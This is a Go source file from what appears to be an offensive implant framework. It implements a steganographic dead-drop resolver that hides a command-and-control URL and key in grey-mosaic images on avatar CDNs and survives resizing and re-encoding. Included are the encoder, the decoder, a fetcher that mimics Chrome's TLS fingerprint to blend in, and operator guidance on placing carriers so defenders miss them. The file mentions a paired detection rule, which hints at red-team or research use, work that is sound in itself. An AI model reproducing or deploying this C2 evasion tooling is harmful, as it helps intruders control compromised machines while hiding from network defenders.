package discovery

// Image dead-drop: a bootstrap payload hidden in the PIXEL STRUCTURE of an
// ordinary-looking image on a public host (T1102.001 Dead Drop Resolver,
// T1027.003 Steganography).
//
// WHY THIS IS NOT THE SAME AS RACCDROP'S PNG CARRIER. That one writes payload
// bytes straight into RGB values, which is efficient (3 bytes per pixel) and
// completely destroyed by any re-encoding. It therefore only works on a host that
// serves the file byte-exact — measured: raw.githubusercontent.com does,
// gravatar.com and avatars.githubusercontent.com do NOT, because they re-render
// per ?s= (255/256/257/512 return four different byte streams).
//
// The hosts that re-render are exactly the ones worth using for a resolver: an
// avatar fetched from a mainstream identity CDN is the least remarkable request an
// implant can make. So this codec gives up capacity to buy survival:
//
//   * the grid is in RELATIVE coordinates, so the decoder does not need to know
//     the pixel dimensions — a resize to any size keeps cell boundaries in place
//   * one cell carries 2 bits as one of FOUR grey levels 64 apart, so a cell mean
//     has to drift by more than 32 before it reads wrong
//   * only the INNER half of each cell is sampled, so resampling bleed from the
//     neighbouring cells never reaches the measurement
//   * cells are grey (R=G=B), which survives chroma subsampling and a forced
//     grayscale conversion — the signal lives in luma only
//   * every bit is stored THREE times, maximally far apart, and decoded by
//     majority vote, so a crop, a watermark or one bad JPEG block cannot take out
//     all copies of the same bit
//
// Capacity is consequently small: 96x96 cells x 2 bits / 3 copies = 768 bytes, of
// which 9 are header. That is the point — this carries a bootstrap address list or
// a C2 URL plus a key, never a payload.
//
// The grid dimensions are FIXED per version rather than written into the image.
// Storing them in the image would need a grid to read them first, and a second
// preamble grid is one more thing to get wrong; a constant costs nothing because
// the decoder is shipped with the implant.
//
// HONEST LIMITS, measured in deaddrop_image_test.go:
//   * survival is a function of how far the host downscales. Below roughly 4
//     sampled pixels per cell the majority vote starts to fail, so the carrier is
//     emitted large and the operator must request a large render.
//   * a host that crops (rather than scales) moves the grid and the payload is
//     gone. Square carriers reduce but do not remove that risk.
//   * a host that re-quantises tone (gamma, auto-contrast, palette reduction)
//     shifts the levels. Not simulated here, so not claimed.
//   * secrecy comes from the secretbox envelope, not from the encoding: anyone
//     who knows the scheme can read the CIPHERTEXT out of the image. That is the
//     same property every other dead-drop in this package has.

import (
	"bytes"
	"context"
	"encoding/binary"
	"fmt"
	"hash/crc32"
	"image"
	"image/color"
	_ "image/jpeg" // carrier may come back re-encoded as JPEG
	"image/png"
	"net/http"
	"time"
)

const (
	// imgGridV1 is the cell count per side for version 1. Fixed, not stored.
	imgGridV1 = 96
	// imgBitsPerCell is how many bits one cell carries (4 grey levels).
	imgBitsPerCell = 2
	// imgCopies is the repetition factor; decoding is a majority vote.
	imgCopies = 3
	// imgLevelStep is the distance between grey levels. A cell mean must drift by
	// more than half of this to be misread.
	imgLevelStep = 64
	// imgLevelBase centres the lowest level inside its band.
	imgLevelBase = 32
	// imgInner is the fraction of a cell actually sampled, centred. Resampling
	// mixes pixels across cell boundaries, so the edges are not trustworthy.
	imgInner = 0.5
	// imgCellPx is the emitted pixel size of one cell. Large enough that a
	// downscale to a quarter still leaves several pixels inside the inner region.
	imgCellPx = 12

	imgMagic0, imgMagic1 = 0x52, 0x44 // "RD"
	imgVersion           = 1
	imgHeaderLen         = 2 + 1 + 2 + 4 // magic | version | length | crc32
)

// imgCells is the total number of cells in the fixed grid.
const imgCells = imgGridV1 * imgGridV1

// ImageCapacity is the largest blob EncodeImageDrop can carry.
func ImageCapacity() int { return imgCells*imgBitsPerCell/imgCopies/8 - imgHeaderLen }

// EncodeImageDrop renders blob into a grey PNG whose cell means carry the data.
// The result is deliberately plain: it is meant to be an avatar or a banner, and
// the operator is expected to recognise that a flat grey mosaic is not one — see
// the honesty note returned by ImageDropGuidance.
func EncodeImageDrop(blob []byte) ([]byte, error) {
	if len(blob) == 0 {
		return nil, fmt.Errorf("image drop: empty blob")
	}
	if len(blob) > ImageCapacity() {
		return nil, fmt.Errorf("image drop: blob is %d bytes, capacity is %d "+
			"(this carries a bootstrap list or a C2 URL, not a payload)", len(blob), ImageCapacity())
	}

	framed := make([]byte, imgHeaderLen+len(blob))
	framed[0], framed[1] = imgMagic0, imgMagic1
	framed[2] = imgVersion
	binary.BigEndian.PutUint16(framed[3:], uint16(len(blob)))
	binary.BigEndian.PutUint32(framed[5:], crc32.ChecksumIEEE(blob))
	copy(framed[imgHeaderLen:], blob)

	// Bits -> cell levels, each bit pair written imgCopies times, spread apart.
	levels := make([]int, imgCells)
	for i := range levels {
		levels[i] = -1
	}
	stride := imgCells / imgCopies
	pairs := len(framed) * 8 / imgBitsPerCell
	for p := 0; p < pairs; p++ {
		hi := bitAt(framed, p*2)
		lo := bitAt(framed, p*2+1)
		lvl := hi<<1 | lo
		for c := 0; c < imgCopies; c++ {
			levels[p+c*stride] = lvl
		}
	}
	// Unused cells get a pseudo-level so the image is not half flat. They are
	// never read, because the length field bounds the decode.
	for i, v := range levels {
		if v < 0 {
			levels[i] = (i*7 + 3) % (1 << imgBitsPerCell)
		}
	}

	side := imgGridV1 * imgCellPx
	img := image.NewNRGBA(image.Rect(0, 0, side, side))
	for cy := 0; cy < imgGridV1; cy++ {
		for cx := 0; cx < imgGridV1; cx++ {
			v := uint8(imgLevelBase + levels[cy*imgGridV1+cx]*imgLevelStep)
			for y := cy * imgCellPx; y < (cy+1)*imgCellPx; y++ {
				for x := cx * imgCellPx; x < (cx+1)*imgCellPx; x++ {
					img.SetNRGBA(x, y, color.NRGBA{R: v, G: v, B: v, A: 255})
				}
			}
		}
	}

	var out bytes.Buffer
	if err := png.Encode(&out, img); err != nil {
		return nil, err
	}
	return out.Bytes(), nil
}

// DecodeImageDrop recovers a blob from a carrier that may have been resized and
// re-encoded. It returns an error rather than a guess: the CRC is checked, so a
// host that mangled the image fails loudly instead of handing the caller noise.
func DecodeImageDrop(img image.Image) ([]byte, error) {
	b := img.Bounds()
	if b.Dx() < imgGridV1 || b.Dy() < imgGridV1 {
		return nil, fmt.Errorf("image drop: %dx%d is too small for a %d-cell grid",
			b.Dx(), b.Dy(), imgGridV1)
	}

	levels := make([]int, imgCells)
	for cy := 0; cy < imgGridV1; cy++ {
		for cx := 0; cx < imgGridV1; cx++ {
			levels[cy*imgGridV1+cx] = sampleCell(img, cx, cy)
		}
	}

	// Majority vote across the copies, then bits.
	stride := imgCells / imgCopies
	pairs := stride
	bits := make([]byte, 0, pairs*2)
	for p := 0; p < pairs; p++ {
		var votes [1 << imgBitsPerCell]int
		for c := 0; c < imgCopies; c++ {
			votes[levels[p+c*stride]]++
		}
		best, bestN := 0, -1
		for lvl, n := range votes {
			if n > bestN {
				best, bestN = lvl, n
			}
		}
		bits = append(bits, byte(best>>1&1), byte(best&1))
	}

	framed := make([]byte, len(bits)/8)
	for i := range framed {
		var v byte
		for k := 0; k < 8; k++ {
			v = v<<1 | bits[i*8+k]
		}
		framed[i] = v
	}

	if len(framed) < imgHeaderLen {
		return nil, fmt.Errorf("image drop: recovered %d bytes, header needs %d", len(framed), imgHeaderLen)
	}
	if framed[0] != imgMagic0 || framed[1] != imgMagic1 {
		return nil, fmt.Errorf("image drop: no carrier header (got %02x%02x) — "+
			"wrong image, or the host re-rendered it beyond recovery", framed[0], framed[1])
	}
	if framed[2] != imgVersion {
		return nil, fmt.Errorf("image drop: carrier version %d, this build decodes %d", framed[2], imgVersion)
	}
	n := int(binary.BigEndian.Uint16(framed[3:]))
	want := binary.BigEndian.Uint32(framed[5:])
	if n == 0 || imgHeaderLen+n > len(framed) {
		return nil, fmt.Errorf("image drop: length %d out of range (capacity %d)", n, len(framed)-imgHeaderLen)
	}
	blob := framed[imgHeaderLen : imgHeaderLen+n]
	if got := crc32.ChecksumIEEE(blob); got != want {
		return nil, fmt.Errorf("image drop: checksum mismatch (%08x != %08x) — "+
			"the pixels changed too much; the host is re-encoding more than this codec tolerates", got, want)
	}
	return blob, nil
}

// sampleCell averages the inner region of one cell and quantises it to a level.
// Coordinates are computed from the ACTUAL bounds, which is what makes the codec
// resize-tolerant: cell (cx,cy) is always the same fraction of the image.
func sampleCell(img image.Image, cx, cy int) int {
	b := img.Bounds()
	fx0 := float64(cx) / imgGridV1
	fx1 := float64(cx+1) / imgGridV1
	fy0 := float64(cy) / imgGridV1
	fy1 := float64(cy+1) / imgGridV1
	// Shrink to the inner region, centred.
	mx := (fx1 - fx0) * (1 - imgInner) / 2
	my := (fy1 - fy0) * (1 - imgInner) / 2
	x0 := b.Min.X + int(float64(b.Dx())*(fx0+mx))
	x1 := b.Min.X + int(float64(b.Dx())*(fx1-mx))
	y0 := b.Min.Y + int(float64(b.Dy())*(fy0+my))
	y1 := b.Min.Y + int(float64(b.Dy())*(fy1-my))
	// A hard downscale can collapse the inner region to nothing; fall back to the
	// single centre pixel rather than dividing by zero.
	if x1 <= x0 {
		x1 = x0 + 1
	}
	if y1 <= y0 {
		y1 = y0 + 1
	}

	var sum, count int
	for y := y0; y < y1 && y < b.Max.Y; y++ {
		for x := x0; x < x1 && x < b.Max.X; x++ {
			r, g, bl, _ := img.At(x, y).RGBA()
			// Rec.601 luma on 8-bit values. The encoder writes R=G=B, so this is
			// exact for an untouched carrier and robust once a host has converted
			// to grayscale or subsampled chroma.
			sum += (299*int(r>>8) + 587*int(g>>8) + 114*int(bl>>8)) / 1000
			count++
		}
	}
	if count == 0 {
		return 0
	}
	mean := sum / count
	lvl := (mean - imgLevelBase + imgLevelStep/2) / imgLevelStep
	if lvl < 0 {
		lvl = 0
	}
	if max := (1 << imgBitsPerCell) - 1; lvl > max {
		lvl = max
	}
	return lvl
}

func bitAt(b []byte, i int) int {
	if i/8 >= len(b) {
		return 0
	}
	return int(b[i/8] >> (7 - i%8) & 1)
}

// ImageDrop fetches a dead-drop out of an image on a public host. It is the one
// drop in this package whose payload survives a host that RE-RENDERS the file,
// which is what makes mainstream avatar and asset CDNs usable.
type ImageDrop struct {
	URL    string
	client *http.Client
}

// NewImageDrop builds an ImageDrop. https goes through the uTLS RoundTripper so
// the fetch carries the same Chrome fingerprint as the rest of the mesh traffic —
// which matters more here than for other drops: the whole premise is that this
// request is indistinguishable from a browser loading an avatar.
func NewImageDrop(rawURL string) *ImageDrop {
	return &ImageDrop{URL: rawURL, client: httpClientForURL(rawURL, 20*time.Second)}
}

func (d *ImageDrop) Name() string { return "image:" + d.URL }

func (d *ImageDrop) Fetch(ctx context.Context) ([][]byte, error) {
	body, err := fetchBody(ctx, d.client, "image drop", d.URL)
	if err != nil {
		return nil, err
	}
	img, _, err := image.Decode(bytes.NewReader([]byte(body)))
	if err != nil {
		return nil, fmt.Errorf("image drop %s: not a decodable image: %w", d.URL, err)
	}
	blob, err := DecodeImageDrop(img)
	if err != nil {
		return nil, fmt.Errorf("image drop %s: %w", d.URL, err)
	}
	return [][]byte{blob}, nil
}

// ImageDropGuidance is the operator-facing honesty surface, mirroring the
// RestGaps convention used by the initial-access modules. It is returned by the
// kitgen command so the limits travel with the artifact.
func ImageDropGuidance() []string {
	return []string{
		fmt.Sprintf("Capacity is %d bytes. This carries a bootstrap multiaddr list or a C2 URL plus a key — never a payload. Encoding a payload is what the byte-exact PNG carrier in RaccDrop is for.", ImageCapacity()),
		"Survival depends on how far the host downscales. The carrier is emitted at " +
			fmt.Sprintf("%dx%d px", imgGridV1*imgCellPx, imgGridV1*imgCellPx) +
			fmt.Sprintf("; request the largest render the host offers (Gravatar: ?s=2048). MEASURED in deaddrop_image_test.go across nearest/box/bilinear downscales: decoding holds at every size down to 192 px (2 source pixels per cell) and fails at 80 px. Between those it is NOT monotonic — 96 px decodes because one source pixel per cell aligns exactly, while 128 px does not, because 1.33 px per cell puts the sample on a neighbour. Do not treat anything below %d px as reliable.", 192),
		"A host that CROPS rather than scales moves the grid and the payload is lost. Gravatar and most avatar CDNs crop to square, which a square carrier survives; a host that crops to a different aspect ratio does not work.",
		"Tone changes are NOT simulated and therefore NOT claimed: auto-contrast, gamma correction or palette reduction shift the grey levels and can break decoding. Verify against the real host before relying on it.",
		"Local damage is repaired, correlated damage is not: each bit is stored three times, 32 cell rows apart, so a watermark or a band of compression damage loses at most one copy and the majority vote recovers it. Damage with the same 32-row period defeats all three copies at once — then the CRC fails and the drop is refused rather than returning noise.",
		"The image looks like a flat grey mosaic, not a photograph. It is unremarkable in a favicon or a tiny avatar slot and obvious at full size — place it where it is only ever rendered small.",
		"Secrecy comes from the secretbox envelope, not the encoding: anyone who knows the scheme reads the CIPHERTEXT out of the image. Without the PSK that is useless, and a forged drop cannot authenticate. Same property as every other drop in this package.",
		"A block-quantised carrier has a luminance histogram with FOUR spikes and no values between them — a strong statistical detection. Paired rules: detection/sigma/deaddrop_image_resolver.yml.",
	}
}
